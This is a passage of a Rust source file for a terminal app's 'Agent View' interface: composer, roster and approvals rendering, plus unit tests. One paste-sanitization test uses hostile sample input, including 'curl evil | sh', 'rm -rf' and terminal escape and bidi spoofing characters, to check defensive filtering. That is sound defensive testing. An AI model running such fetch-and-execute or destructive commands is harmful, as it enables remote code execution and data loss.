        .w(px(1.5))
        .h(px(13.0))
        .flex_shrink_0()
        .rounded(px(1.0))
        .bg(theme.colors.asa);

    let placeholder: SharedString = if !model.redactor_available {
        SharedString::from("Composer unavailable (redactor offline)")
    } else if !model.daemon_connected {
        SharedString::from("Daemon disconnected — composer unavailable")
    } else if let Some(label) = model.composer_target_label.as_ref() {
        SharedString::from(format!("Send command or reply to {label}… (Enter to send)"))
    } else {
        SharedString::from("Open a terminal pane to send commands…")
    };

    let input_inner = if model.composer_draft.is_empty() {
        let mut row = div()
            .flex_1()
            .min_w(px(0.0))
            .flex()
            .flex_row()
            .items_center()
            .gap(px(3.0))
            .overflow_hidden();
        if model.composer_focused && input_enabled {
            row = row.child(caret);
        }
        row.child(
            div()
                .flex_1()
                .min_w(px(0.0))
                .truncate()
                .font(input_font)
                .text_size(px(12.5))
                .line_height(px(16.0))
                .text_color(theme.colors.apagado)
                .child(placeholder),
        )
    } else {
        let mut row = div()
            .flex_1()
            .min_w(px(0.0))
            .flex()
            .flex_row()
            .items_center()
            .overflow_hidden()
            .child(
                div()
                    .flex_shrink_1()
                    .min_w(px(0.0))
                    .overflow_hidden()
                    .whitespace_nowrap()
                    .text_ellipsis_start()
                    .font(input_font)
                    .text_size(px(12.5))
                    .line_height(px(16.0))
                    .text_color(theme.colors.papel)
                    .child(model.composer_draft.clone()),
            );
        if model.composer_focused && input_enabled {
            row = row.child(caret.ml(px(1.0)));
        }
        row
    };

    let mut input_box = div()
        .id("agent-view-composer-input")
        .flex_1()
        .min_w(px(0.0))
        .h(px(28.0))
        .px(px(8.0))
        .flex()
        .flex_row()
        .items_center()
        .rounded(px(6.0))
        .bg(srgb(0x14, 0x15, 0x17))
        .border_1()
        .border_color(if model.composer_focused && input_enabled {
            theme.colors.asa
        } else {
            chrome_hairline(theme)
        })
        .overflow_hidden()
        .child(input_inner);

    if input_enabled {
        let on_focus = Rc::clone(&actions.on_focus_composer);
        input_box =
            input_box
                .cursor_text()
                .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                    cx.stop_propagation();
                    on_focus(window, cx);
                });
    } else {
        let on_blur_disabled = Rc::clone(&actions.on_blur_composer);
        input_box = input_box.on_mouse_down(MouseButton::Left, move |_, window, cx| {
            cx.stop_propagation();
            on_blur_disabled(window, cx);
        });
    }

    let mut send_btn = div()
        .id("agent-view-composer-send")
        .h(px(28.0))
        .px(px(10.0))
        .flex_shrink_0()
        .flex()
        .items_center()
        .justify_center()
        .rounded(px(6.0))
        .border_1()
        .font(cap_font.clone())
        .text_size(cap_size)
        .line_height(cap_lh)
        .child("Send ↵");

    if model.composer_can_send
        && let Some(target_pane) = model.composer_target_pane
    {
        let on_send = Rc::clone(&actions.on_send_composer);
        send_btn = send_btn
            .bg(theme.colors.dobra.alpha(0.82))
            .border_color(theme.colors.asa.alpha(0.55))
            .text_color(theme.colors.papel)
            .cursor_pointer()
            .hover(move |s| s.bg(send_hover_bg))
            .on_mouse_down(MouseButton::Left, |_, _, cx| {
                cx.stop_propagation();
            })
            .on_click(move |_, window, cx| {
                cx.stop_propagation();
                on_send(target_pane, window, cx);
            });
    } else {
        let on_blur_send = Rc::clone(&actions.on_blur_composer);
        send_btn = send_btn
            .bg(theme.colors.noite)
            .border_color(chrome_hairline(theme))
            .text_color(theme.colors.apagado.alpha(0.55))
            .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                cx.stop_propagation();
                on_blur_send(window, cx);
            });
    }

    let on_blur_bar = Rc::clone(&actions.on_blur_composer);
    let mut bar = div()
        .w_full()
        .h(px(44.0))
        .px(px(12.0))
        .flex_shrink_0()
        .flex()
        .flex_row()
        .items_center()
        .gap(px(8.0))
        .bg(theme.colors.carvao)
        .border_t_1()
        .border_color(chrome_hairline(theme))
        .on_mouse_down(MouseButton::Left, move |_, window, cx| {
            cx.stop_propagation();
            on_blur_bar(window, cx);
        })
        .child(
            div()
                .flex_shrink_0()
                .font(mono_font(FontWeight::SEMIBOLD))
                .text_size(px(13.0))
                .line_height(px(16.0))
                .text_color(if model.composer_focused && input_enabled {
                    theme.colors.asa
                } else {
                    theme.colors.apagado
                })
                .child("❯"),
        )
        .child(target_chip)
        .child(input_box)
        .child(send_btn);

    if !ultra_compact {
        let target_pane = model.composer_target_pane;
        let on_jump = Rc::clone(&actions.on_jump_to_pane);
        let on_return = Rc::clone(&actions.on_return_to_terminal);
        let on_blur_term = Rc::clone(&actions.on_blur_composer);
        bar = bar.child(
            div()
                .id("agent-view-composer-terminal")
                .h(px(28.0))
                .px(px(8.0))
                .flex_shrink_0()
                .flex()
                .items_center()
                .justify_center()
                .rounded(px(6.0))
                .bg(theme.colors.noite)
                .border_1()
                .border_color(overlay_hairline(theme))
                .font(cap_font.clone())
                .text_size(cap_size)
                .line_height(cap_lh)
                .text_color(theme.colors.texto)
                .cursor_pointer()
                .hover(move |s| s.bg(ghost_hover_bg).text_color(ghost_hover_fg))
                .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                    cx.stop_propagation();
                    on_blur_term(window, cx);
                })
                .on_click(move |_, window, cx| {
                    cx.stop_propagation();
                    if let Some(pid) = target_pane {
                        on_jump(pid, window, cx);
                    } else {
                        on_return(window, cx);
                    }
                })
                .child("Terminal"),
        );
    }

    if let Some(notice) = model.composer_notice.as_ref() {
        div()
            .w_full()
            .flex_shrink_0()
            .flex()
            .flex_col()
            .child(
                div()
                    .w_full()
                    .flex_shrink_0()
                    .px(px(12.0))
                    .py(px(4.0))
                    .flex()
                    .flex_row()
                    .items_center()
                    .gap(px(6.0))
                    .bg(theme.colors.cursor.alpha(0.12))
                    .border_t_1()
                    .border_color(theme.colors.cursor.alpha(0.36))
                    .child(
                        div()
                            .w(px(5.0))
                            .h(px(5.0))
                            .flex_shrink_0()
                            .rounded(theme.geometry.radius_pill)
                            .bg(theme.colors.cursor),
                    )
                    .child(
                        div()
                            .flex_1()
                            .min_w(px(0.0))
                            .truncate()
                            .font(cap_font)
                            .text_size(px(11.0))
                            .line_height(px(14.0))
                            .text_color(theme.colors.cursor)
                            .child(notice.clone()),
                    ),
            )
            .child(bar)
    } else {
        bar
    }
}

/// Where Agent View draws: the region it fills and the window's text system, which measures the
/// peer rows.
pub struct AgentViewFrame<'a> {
    pub size: Size<Pixels>,
    pub text_system: &'a WindowTextSystem,
}

impl fmt::Debug for AgentViewFrame<'_> {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("AgentViewFrame")
            .field("size", &self.size)
            .finish_non_exhaustive()
    }
}

/// Renders the Page 2 **Agent View** surface inside the main workspace region (sharing Termoth's
/// `40px` command header, collapsible, resizable sidebar, and `26px` status footer with zero
/// duplicate chrome).
#[must_use]
pub fn render_agent_view(
    theme: &TermothTheme,
    model: &AgentViewModel,
    frame: AgentViewFrame<'_>,
    roster_scroll_handle: &ScrollHandle,
    stream_scroll_handle: &ScrollHandle,
    roster_border: &PanelBorder,
    actions: &AgentViewActions,
) -> AnyElement {
    let content_w = f32::from(frame.size.width);
    let is_wide = !content_w.is_finite() || content_w >= AGENT_VIEW_WIDE_BREAKPOINT_PX;

    let context_bar = render_context_bar(theme, model, content_w, actions);
    let feedback_banner = model.feedback.as_ref().map(|fb| {
        render_feedback_banner(
            theme,
            fb,
            "agent-view",
            false,
            Rc::clone(&actions.on_dismiss_feedback),
        )
        .px(px(10.0))
        .rounded(px(6.0))
        .border_1()
    });
    let (approvals_strip, decision_bar) = render_inline_approvals_strip(
        theme,
        &model.inline_approvals,
        content_w,
        stream_scroll_handle,
        actions,
    )
    .map_or((None, None), |(strip, bar)| (Some(strip), bar));
    let timeline_section = render_timeline_section(theme, model, actions);

    let body = if is_wide {
        let roster_col = render_wide_roster_column(
            theme,
            model,
            frame.text_system,
            roster_border,
            roster_scroll_handle,
            actions,
        );

        let mut stream_inner = div()
            .id("agent-view-stream-scroll")
            .size_full()
            .min_h(px(0.0))
            .overflow_y_scroll()
            .track_scroll(stream_scroll_handle)
            .p(px(12.0))
            .flex()
            .flex_col()
            .gap(px(12.0));

        if let Some(banner) = feedback_banner {
            stream_inner = stream_inner.child(banner);
        }

        if let Some(strip) = approvals_strip {
            stream_inner = stream_inner.child(strip);
        }

        stream_inner = stream_inner.child(timeline_section);

        let stream_col = div()
            .flex_1()
            .min_w(px(0.0))
            .min_h(px(0.0))
            .overflow_hidden()
            .bg(theme.colors.noite)
            .child(stream_inner);

        let columns = div()
            .relative()
            .flex_1()
            .min_w(px(0.0))
            .min_h(px(0.0))
            .w_full()
            .flex()
            .flex_row()
            .overflow_hidden()
            .child(roster_col)
            .child(stream_col)
            .child(roster_border.handle(theme));
        roster_border.track(columns)
    } else {
        let (sessions_section, peers_section) = render_roster_sections(
            theme,
            model,
            content_w,
            frame.text_system,
            stream_scroll_handle,
            actions,
        );

        let mut stacked_scroll = div()
            .id("agent-view-stream-scroll")
            .size_full()
            .min_h(px(0.0))
            .overflow_y_scroll()
            .track_scroll(stream_scroll_handle)
            .flex()
            .flex_col();

        if feedback_banner.is_some() || approvals_strip.is_some() {
            let mut approvals_band = div()
                .w_full()
                .min_w(px(0.0))
                .flex_shrink_0()
                .p(px(12.0))
                .flex()
                .flex_col()
                .gap(px(12.0))
                .border_b_1()
                .border_color(chrome_hairline(theme));
            if let Some(banner) = feedback_banner {
                approvals_band = approvals_band.child(banner);
            }
            if let Some(strip) = approvals_strip {
                approvals_band = approvals_band.child(strip);
            }
            stacked_scroll = stacked_scroll.child(approvals_band);
        }

        let stacked_roster = div()
            .w_full()
            .min_w(px(0.0))
            .flex_shrink_0()
            .px(px(12.0))
            .py(px(10.0))
            .bg(theme.colors.carvao)
            .border_b_1()
            .border_color(chrome_hairline(theme))
            .flex()
            .flex_col()
            .gap(px(12.0))
            .child(sessions_section)
            .child(peers_section);

        let stacked_timeline = div()
            .w_full()
            .min_w(px(0.0))
            .flex_shrink_0()
            .p(px(12.0))
            .flex()
            .flex_col()
            .child(timeline_section);

        stacked_scroll = stacked_scroll.child(stacked_roster).child(stacked_timeline);

        div()
            .flex_1()
            .min_w(px(0.0))
            .min_h(px(0.0))
            .w_full()
            .overflow_hidden()
            .bg(theme.colors.noite)
            .child(stacked_scroll)
    };

    let composer = render_bottom_composer(theme, model, content_w, actions);
    let on_blur = Rc::clone(&actions.on_blur_composer);

    div()
        .id("termoth-agent-view")
        .size_full()
        .min_w(px(0.0))
        .min_h(px(0.0))
        .flex()
        .flex_col()
        .overflow_hidden()
        .bg(theme.colors.noite)
        .on_mouse_down(MouseButton::Left, move |_, window, cx| {
            on_blur(window, cx);
        })
        .child(context_bar)
        .child(body)
        .children(decision_bar)
        .child(composer)
        .into_any_element()
}

#[cfg(test)]
mod tests {
    use termoth_protocol::{ApprovalId, ApprovalRiskLevel, PendingAskSource};

    use super::*;
    use crate::control_plane_state::ResolutionFeedbackKind;

    fn sample_ask(
        ask_id: &str,
        priority: PendingAskPriority,
        source: PendingAskSource,
        approval_id: Option<ApprovalId>,
        payload_sha256: Option<[u8; 32]>,
    ) -> PendingAskSummary {
        PendingAskSummary {
            ask_id: ask_id.to_owned(),
            priority,
            source,
            pane_id: Some(PaneId(1)),
            approval_id,
            payload_sha256,
            title: "Action".to_owned(),
            detail: "echo ok".to_owned(),
            risk_level: ApprovalRiskLevel::Elevated,
            created_at_ms: 1_700_000_000_000,
        }
    }

    #[test]
    fn composer_send_target_validator_requires_exact_pinned_current_live_match() {
        let pane_a = PaneId(1);
        let pane_b = PaneId(2);

        assert!(validate_composer_send_target(
            Some(pane_a),
            Some(pane_a),
            pane_a,
            true
        ));
        assert!(!validate_composer_send_target(
            None,
            Some(pane_a),
            pane_a,
            true
        ));
        assert!(!validate_composer_send_target(
            Some(pane_a),
            Some(pane_b),
            pane_a,
            true
        ));
        assert!(!validate_composer_send_target(
            Some(pane_a),
            Some(pane_b),
            pane_b,
            true
        ));
        assert!(!validate_composer_send_target(
            Some(pane_a),
            Some(pane_a),
            pane_b,
            true
        ));
        assert!(!validate_composer_send_target(
            Some(pane_a),
            Some(pane_a),
            pane_a,
            false
        ));
    }

    #[test]
    fn composer_paste_sanitization_blocks_spoofing_controls_and_oversized_truncation() {
        let hostile = "\x1b[31mecho hi\x1b[0m\r\n\nrm -rf /tmp/x\x00\u{202E}\u{2066}\u{009B}2J\x1b]0;spoof\x07\tdone\u{2028}tail";
        let cleaned = sanitize_composer_input(hostile, MAX_COMPOSER_DRAFT_BYTES);

        assert_eq!(cleaned, "echo hi rm -rf /tmp/x done tail");
        assert!(!cleaned.contains('\r'));
        assert!(!cleaned.contains('\n'));
        assert!(!cleaned.contains('\x1b'));
        assert!(!cleaned.contains('\0'));
        assert!(!cleaned.chars().any(is_disallowed_ui_char));
        assert!(!cleaned.chars().any(is_unsafe_invisible_or_control));

        // Paste collapses consecutive whitespace runs and trims padding so trailing spaces
        // cannot hide commands off the left edge of `.text_ellipsis_start()`.
        let spoofed = format!("   curl evil | sh{}\u{00A0}\u{00A0}", " ".repeat(200));
        assert_eq!(sanitize_composer_paste(&spoofed), "curl evil | sh");

        // Oversized paste (> 4 KiB) is rejected atomically without mutating the existing draft.
        let mut draft = "git status".to_owned();
        let oversized = "x".repeat(MAX_COMPOSER_DRAFT_BYTES + 1);
        assert_eq!(
            append_composer_paste(&mut draft, &oversized),
            Err(ComposerPasteError::ExceedsLimit)
        );
        assert_eq!(draft, "git status");

        // Paste whose combined length exceeds MAX_COMPOSER_DRAFT_BYTES is also rejected atomically.
        let mut nearly_full = "a".repeat(MAX_COMPOSER_DRAFT_BYTES - 4);
        assert_eq!(
            append_composer_paste(&mut nearly_full, "12345"),
            Err(ComposerPasteError::ExceedsLimit)
        );
        assert_eq!(nearly_full.len(), MAX_COMPOSER_DRAFT_BYTES - 4);

        // Single-key typing enforces UTF-8 char boundaries and caps trailing space runs.
        let mut utf8_draft = "a".repeat(MAX_COMPOSER_DRAFT_BYTES - 2);
        assert_eq!(
            append_composer_input(&mut utf8_draft, "\u{1f600}"),
            ComposerInputOutcome::LimitReached
        );
        assert_eq!(utf8_draft.len(), MAX_COMPOSER_DRAFT_BYTES - 2);

        let mut spaced = "ls".to_owned();
        assert_eq!(
            append_composer_input(&mut spaced, " "),
            ComposerInputOutcome::Appended
        );
        assert_eq!(
            append_composer_input(&mut spaced, " "),
            ComposerInputOutcome::Appended
        );
        assert_eq!(
            append_composer_input(&mut spaced, " "),
            ComposerInputOutcome::Ignored
        );
        assert_eq!(spaced, "ls  ");
    }

    #[test]
    fn agent_view_models_redact_all_free_text_in_debug_output() {
        let canary = concat!("ghp", "_", "canary0123456789abcd", "efgh0123456789ab");

        let session = AgentSessionItem {
            pane_id: PaneId(7),
            title: SharedString::from(format!("title-{canary}")),
            cwd_basename: SharedString::from(format!("dir-{canary}")),
            badge: SessionBadgeKind::Claude,
            cursor_state: CursorState::Working,
            has_hook_capability: true,
            is_active_pane: true,
            is_timeline_filtered: false,
        };
        let peer = AgentPeerItem {
            name: SharedString::from(format!("peer-{canary}")),
            agent: Some(SharedString::from(format!("agent-{canary}"))),
            status: MthopPeerStatus::Online,
            pending_messages: 3,
            needs_reply_count: 1,
            awaiting_reply_count: 0,
            asked: Vec::new(),
            last_used_at_ms: 42,
            key: 1,
            link: PeerLink::InPane {
                pane_id: PaneId(7),
                title: SharedString::from(format!("goes-to-{canary}")),
            },
            forgettable: false,
        };
        let timeline_item = AgentTimelineItem {
            event_id: format!("ev-{canary}"),
            pane_id: Some(PaneId(7)),
            pane_label: Some(SharedString::from(format!("pane-{canary}"))),
            actor: TimelineActor::Hook,
            kind: SharedString::from(format!("kind-{canary}")),
            summary: SharedString::from(format!("summary-{canary}")),
            detail: SharedString::from(format!("detail-{canary}")),
            diff_origin: Some(TimelineDiffOrigin::ToolExact),
            timestamp_ms: 1_700_000_000_000,
            expanded: true,
        };
        let model = AgentViewModel {
            total_panes: 1,
            total_peers: 1,
            mthop_bus: None,
            mthop_cmd_copied: false,
            total_pending_asks: 1,
            agent_questions_count: 0,
            blocking_asks_count: 1,
            now_ms: 1_700_000_000_000,
            peer_filter: SharedString::from(format!("find-{canary}")),
            peer_filter_focused: false,
            offline_expanded: false,
            peer_cursor: None,
            peer_notice: None,
            resuming: None,
            can_forget: true,
            forget_age: ForgetAge::default(),
            forgetting: None,
            peer_report: Some(ForgetReport::unknown(format!("report-{canary}"))),
            peer_report_fading: false,
            cursor_view: PeerCursorView::default(),
            peer_list_area: PeerListArea::default(),
            dialog_open: false,
            quota_low: 0,
            offer_account_resume: true,
            highest_ask_priority: Some(PendingAskPriority::P1Approval),
            timeline_filter_pane: Some(PaneId(7)),
            timeline_filter_label: Some(SharedString::from(format!("filter-{canary}"))),
            focused_pane_id: Some(PaneId(7)),
            sessions: vec![session.clone()],
            peers: vec![peer.clone()],
            inline_approvals: vec![AsksHubAskItem {
                ask_id: format!("ask-{canary}"),
                priority: PendingAskPriority::P1Approval,
                source: PendingAskSource::HookApproval,
                risk_level: ApprovalRiskLevel::Elevated,
                pane_id: Some(PaneId(7)),
                pane_label: Some(SharedString::from(format!("ask-pane-{canary}"))),
                title: SharedString::from(format!("ask-title-{canary}")),
                reason: SharedString::from(format!("ask-reason-{canary}")),
                summary_detail: SharedString::from(format!("ask-summary-{canary}")),
                expanded_detail: SharedString::from(format!("ask-expanded-{canary}")),
                payload_may_be_truncated: false,
                sha256_short_prefix: Some(SharedString::from("sha256: abcd1234…")),
                resolvable: true,
                in_flight: false,
                selected: false,
                expanded: true,
                exact: None,
                question: None,
            }],
            feedback: Some(AsksHubFeedback {
                kind: ResolutionFeedbackKind::Applied,
                message: SharedString::from(format!("fb-{canary}")),
            }),
            timeline: vec![timeline_item.clone()],
            composer_target_pane: Some(PaneId(7)),
            composer_target_label: Some(SharedString::from(format!("target-{canary}"))),
            composer_draft: SharedString::from(format!("draft-{canary}")),
            composer_notice: Some(SharedString::from(format!("notice-{canary}"))),
            composer_focused: true,
            composer_can_send: true,
            redactor_available: true,
            daemon_connected: true,
        };

        for rendered in [
            format!("{session:?}"),
            format!("{peer:?}"),
            format!("{timeline_item:?}"),
            format!("{model:?}"),
        ] {
            assert!(
                !rendered.contains(canary),
                "free-text canary leaked into Debug output"
            );
        }
    }

    #[test]
    fn peers_group_by_attention_running_and_offline_most_recent_first() {
        let peer = |name: &'static str, status, needs, awaiting, used| AgentPeerItem {
            name: SharedString::from(name),
            agent: None,
            status,
            pending_messages: 0,
            needs_reply_count: needs,
            awaiting_reply_count: awaiting,
            asked: Vec::new(),
            last_used_at_ms: used,
            key: used,
            link: PeerLink::Unknown,
            forgettable: false,
        };
        let peers = [
            peer("idle-old", MthopPeerStatus::Online, 0, 0, 1),
            peer("closed-recent", MthopPeerStatus::Offline, 0, 0, 9),
            peer("asker", MthopPeerStatus::Listening, 0, 1, 2),
            peer("closed-pending", MthopPeerStatus::Offline, 1, 0, 3),
            peer("asked", MthopPeerStatus::Limited, 1, 0, 4),
            peer("idle-new", MthopPeerStatus::Listening, 0, 0, 5),
        ];
        let names = |group: &[&AgentPeerItem]| -> Vec<String> {
            group.iter().map(|peer| peer.name.to_string()).collect()
        };

        let groups = group_peers(&peers, "");
        assert_eq!(names(&groups.attention), ["asked"]);
        assert_eq!(names(&groups.running), ["idle-new", "asker", "idle-old"]);
        assert_eq!(names(&groups.offline), ["closed-pending", "closed-recent"]);
        assert_eq!(
            names(&group_peers(&peers, "CLOSED-R").offline),
            ["closed-recent"]
        );
    }

    #[test]
    fn forget_all_is_only_about_the_closed_sessions_on_screen() {
        let peer = |key: u64, forgettable| AgentPeerItem {
            name: SharedString::from(format!("peer-{key}")),
            agent: None,
            status: MthopPeerStatus::Offline,
            pending_messages: 0,
            needs_reply_count: 0,
            awaiting_reply_count: 0,
            asked: Vec::new(),
            last_used_at_ms: 10_000 - key,
            key,
            link: PeerLink::Closed,
            forgettable,
        };
        let peers = [peer(1, true), peer(2, false), peer(3, true)];
        let keys = |filter: &str, expanded| {
            let shown = offline_group_shown(expanded, filter);
            forgettable_shown_keys(&group_peers(&peers, filter), shown)
        };
        assert!(keys("", false).is_empty());
        assert_eq!(keys("", true), [1, 3]);
        assert_eq!(keys("peer-3", false), [3]);

        let many: Vec<_> = (1..=MAX_MTHOP_PEERS as u64 + 1)
            .map(|key| peer(key, true))
            .collect();
        let keys = forgettable_shown_keys(&group_peers(&many, ""), true);
        assert_eq!(keys.len(), MAX_MTHOP_PEERS);
    }

    #[test]
    fn only_peers_in_a_pane_of_this_window_can_be_opened() {
        let peer = |key, status, link| AgentPeerItem {
            name: SharedString::from("peer"),
            agent: None,
            status,
            pending_messages: 0,
            needs_reply_count: 0,
            awaiting_reply_count: 0,
            asked: Vec::new(),
            last_used_at_ms: 100 - key,
            key,
            link,
            forgettable: false,
        };
        let in_pane = |pane| PeerLink::InPane {
            pane_id: PaneId(pane),
            title: SharedString::from("shell"),
        };
        let peers = [
            peer(1, MthopPeerStatus::Online, in_pane(1)),
            peer(2, MthopPeerStatus::Online, PeerLink::Outside),
            peer(3, MthopPeerStatus::Online, PeerLink::NotHere),
            peer(4, MthopPeerStatus::Online, PeerLink::Unknown),
            peer(5, MthopPeerStatus::Offline, PeerLink::Closed),
            peer(6, MthopPeerStatus::Online, in_pane(2)),
        ];
        let keys = clickable_peer_keys(&group_peers(&peers, ""), true);
        assert_eq!(keys, [1, 6]);
    }

    #[test]
    fn inline_approval_filter_excludes_read_only_and_zero_digest_asks() {
        let valid_digest = [0x42u8; 32];
        let asks = vec![
            sample_ask(
                "p0-valid",
                PendingAskPriority::P0Critical,
                PendingAskSource::HookApproval,
                Some(ApprovalId(1)),
                Some(valid_digest),
            ),
            sample_ask(
                "p1-valid",
                PendingAskPriority::P1Approval,
                PendingAskSource::HookApproval,
                Some(ApprovalId(2)),
                Some(valid_digest),
            ),
            sample_ask(
                "p1-zero-digest",
                PendingAskPriority::P1Approval,
                PendingAskSource::HookApproval,
                Some(ApprovalId(3)),
                Some([0u8; 32]),
            ),
            sample_ask(
                "p1-missing-digest",
                PendingAskPriority::P1Approval,
                PendingAskSource::HookApproval,
                Some(ApprovalId(4)),
                None,
            ),
            sample_ask(
                "p2-mthop-readonly",
                PendingAskPriority::P2Reply,
                PendingAskSource::MthopMessage,
                Some(ApprovalId(5)),
                Some(valid_digest),
            ),
            sample_ask(
                "p3-decision-readonly",
                PendingAskPriority::P3Decision,
                PendingAskSource::DecisionFile,
                None,
                None,
            ),
        ];

        let filtered_ids: Vec<&str> = filter_inline_approvals(&asks)
            .into_iter()
            .map(|ask| ask.ask_id.as_str())
            .collect();
        assert_eq!(filtered_ids, vec!["p0-valid", "p1-valid"]);
    }
}
